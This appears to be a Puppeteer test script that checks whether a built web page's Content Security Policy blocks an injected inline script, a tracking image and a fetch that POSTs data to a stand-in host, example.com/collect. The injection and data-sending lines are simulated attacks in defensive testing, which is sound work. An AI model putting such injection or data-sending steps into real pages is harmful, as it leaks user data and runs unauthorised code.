const path = require("path");
const ROOT = path.join(__dirname, "..");
const puppeteer = require("puppeteer-core");
(async () => {
  const browser = await puppeteer.launch({ executablePath: process.env.CHROME_PATH || "/usr/bin/google-chrome", headless: true, args: ["--no-sandbox"] });
  const page = await browser.newPage();
  const refused = []; page.on("console", m => { if (/Refused|Content Security/i.test(m.text())) refused.push(m.text().slice(0, 110)); });
  await page.goto("file://" + path.join(ROOT, "dist", "index.html"), { waitUntil: "load" });
  const r = await page.evaluate(async () => {
    window.__ran = false;
    const s = document.createElement("script"); s.textContent = "window.__ran = true"; document.body.append(s);   // injected code
    const img = document.createElement("img"); img.src = "https://example.com/track.gif"; document.body.append(img); // outside image
    let fetched = "sent";
    try { await fetch("https://example.com/collect", { method: "POST", body: "data" }); } catch (e) { fetched = "blocked"; }
    return { injectedScriptRan: window.__ran, dataSend: fetched };
  });
  await new Promise(r => setTimeout(r, 300));
  console.log(JSON.stringify(r)); console.log("browser refusals logged:", refused.length); refused.forEach(x => console.log("  -", x));
  await browser.close();
})();
